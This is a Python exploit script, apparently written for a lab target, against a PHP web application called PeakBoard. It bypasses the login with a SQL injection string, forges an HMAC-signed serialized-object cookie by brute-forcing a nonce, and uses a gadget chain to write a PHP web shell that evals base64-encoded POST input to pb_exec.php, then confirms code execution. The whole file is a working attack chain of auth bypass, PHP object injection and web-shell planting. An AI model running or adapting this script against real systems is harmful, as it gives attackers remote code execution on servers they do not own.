"""Establish a temporary PHP helper on the authorized SQ9 lab."""

import base64
import getpass
import hashlib
import hmac
import os
import sys
import time
import zlib

import requests


BASE_KEY = os.environ.get("SQ9_HMAC_BASE_KEY") or getpass.getpass(
    "Parte fixa da chave HMAC da sua instância (APP_SECRET): "
)
if not BASE_KEY:
    raise SystemExit("A parte fixa da chave HMAC é obrigatória")
base = "http://" + sys.argv[1]
session = requests.Session()
response = session.post(base + "/login.php", data={"username": "admin'-- -", "password": "x"}, timeout=8)
session_id = session.cookies.get("PHPSESSID")
if not session_id or not response.url.endswith("dashboard.php"):
    raise SystemExit("Could not obtain PeakBoard session")


def php_string(value):
    return f's:{len(value.encode())}:"{value}";'


def make_cookie(nonce):
    helper = '<?php if(isset($_POST["c"])){ eval(base64_decode($_POST["c"])); } ?>'
    warmer = 'O:11:"CacheWarmer":2:{' + php_string("storePath") + php_string("/var/www/html") + php_string("entryKey") + php_string("pb_exec.php") + '}'
    processor = 'O:14:"BatchProcessor":2:{' + php_string("handler") + warmer + php_string("pending") + php_string(helper) + '}'
    payload = 'a:1:{' + php_string("preferences") + processor + '}'
    compressed = zlib.compress(payload.encode(), 6)
    digest = hmac.new((BASE_KEY + nonce).encode(), compressed, hashlib.sha256).hexdigest().encode()
    return base64.b64encode(digest + b"." + compressed).decode()


command = base64.b64encode(b'echo "SQ9_EXEC_OK";').decode()
for number in range(256):
    nonce = f"{number:02x}"
    headers = {"Cookie": "PHPSESSID=" + session_id + "; pb_prefs=" + make_cookie(nonce)}
    session.get(base + "/dashboard.php", headers=headers, timeout=8, allow_redirects=False)
    check = session.post(base + "/pb_exec.php", data={"c": command}, timeout=8, allow_redirects=False)
    if "SQ9_EXEC_OK" in check.text:
        print("nonce:", nonce, "helper:", "/pb_exec.php", flush=True)
        break
    time.sleep(0.1)
else:
    raise SystemExit("No nonce in expected range worked")
